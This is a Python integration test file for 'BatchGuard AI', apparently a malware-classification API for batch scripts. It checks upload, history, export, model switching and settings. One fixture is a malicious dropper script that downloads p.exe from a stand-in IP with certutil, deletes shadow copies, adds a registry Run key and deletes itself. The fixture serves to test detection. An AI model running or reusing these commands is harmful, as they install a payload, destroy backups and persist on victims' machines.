"""End-to-end integration tests for full BatchGuard AI API workflow."""

from fastapi.testclient import TestClient

from app.main import app


def test_full_upload_history_result_export_delete_workflow() -> None:
    benign_script = b"@echo off\r\nREM Routine log copy\r\nxcopy C:\\Logs\\*.log D:\\Backup\\ /Y\r\n"
    malicious_script = (
        b"@echo off\r\n"
        b"certutil -urlcache -split -f http://203.0.113.44/p.exe \"%TEMP%\\p.exe\"\r\n"
        b"vssadmin delete shadows /all /quiet\r\n"
        b"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Svc /d \"%TEMP%\\p.exe\" /f\r\n"
        b"del /f /q \"%~f0\"\r\n"
    )

    with TestClient(app) as client:
        # 1. Upload benign script
        r1 = client.post(
            "/api/v1/analysis/upload",
            files={"file": ("backup.bat", benign_script, "text/plain")},
        )
        assert r1.status_code == 201
        d1 = r1.json()
        assert d1["classification"] == "Benign"
        assert d1["raw_content"].startswith("@echo off")
        assert len(d1["agent_trace"]["tools_called"]) == 8

        # 2. Upload malicious script
        r2 = client.post(
            "/api/v1/analysis/upload",
            files={"file": ("dropper.cmd", malicious_script, "text/plain")},
        )
        assert r2.status_code == 201
        d2 = r2.json()
        assert d2["classification"] == "Malicious"
        assert d2["risk_score"] >= 65.0
        assert len(d2["static_analysis"]["findings"]) >= 4

        # 3. Security rejection for disallowed extension
        r_bad = client.post(
            "/api/v1/analysis/upload",
            files={"file": ("malware.exe", b"MZ\x00\x00", "application/octet-stream")},
        )
        assert r_bad.status_code == 400

        # 4. History listing & filtering
        h_all = client.get("/api/v1/analysis/history").json()
        assert h_all["total"] >= 2
        h_mal = client.get("/api/v1/analysis/history?classification=Malicious").json()
        assert any(item["id"] == d2["id"] for item in h_mal["items"])

        # 5. Detail & Export (Markdown + JSON)
        detail = client.get(f"/api/v1/analysis/{d2['id']}").json()
        assert detail["sha256"] == d2["sha256"]

        md_resp = client.get(f"/api/v1/analysis/{d2['id']}/export?format=markdown")
        assert md_resp.status_code == 200
        assert "BatchGuard AI Analysis Report" in md_resp.text

        json_resp = client.get(f"/api/v1/analysis/{d2['id']}/export?format=json")
        assert json_resp.status_code == 200
        assert json_resp.json()["id"] == d2["id"]

        # 6. ML Ops & Settings endpoints + verified synced model inference
        models_resp = client.get("/api/v1/models")
        assert models_resp.status_code == 200
        models_data = models_resp.json()
        assert len(models_data["models"]) == 3
        assert models_data["active_model_id"] == "lightgbm_v1.0.0"
        assert d2["ml_prediction"]["available"] is True
        assert d2["ml_prediction"]["predicted_label"] == "Malicious"

        # Verify model switching works cleanly across synced models
        assert client.post("/api/v1/models/svm_v1.0.0/activate").status_code == 200
        r_svm = client.post(
            "/api/v1/analysis/upload",
            files={"file": ("dropper_svm.bat", malicious_script, "text/plain")},
        )
        assert r_svm.status_code == 201
        assert r_svm.json()["ml_prediction"]["model_id"] == "svm_v1.0.0"
        assert client.delete(f"/api/v1/analysis/{r_svm.json()['id']}").status_code == 200
        # Restore active model to lightgbm_v1.0.0
        assert client.post("/api/v1/models/lightgbm_v1.0.0/activate").status_code == 200

        eval_resp = client.get("/api/v1/evaluation")
        assert eval_resp.status_code == 200
        assert eval_resp.json()["available"] is True
        assert len(eval_resp.json()["confusion_matrices"]) == 3

        ds_resp = client.get("/api/v1/datasets")
        assert ds_resp.status_code == 200
        assert ds_resp.json()["available"] is True

        assert client.get("/api/v1/training/runs").status_code == 200
        settings_data = client.get("/api/v1/settings").json()
        assert settings_data["security"]["never_execute_uploaded_files"] is True
        assert settings_data["ai_agent"]["api_key_stored_in_source"] is False

        # 7. Cleanup records
        assert client.delete(f"/api/v1/analysis/{d1['id']}").status_code == 200
        assert client.delete(f"/api/v1/analysis/{d2['id']}").status_code == 200
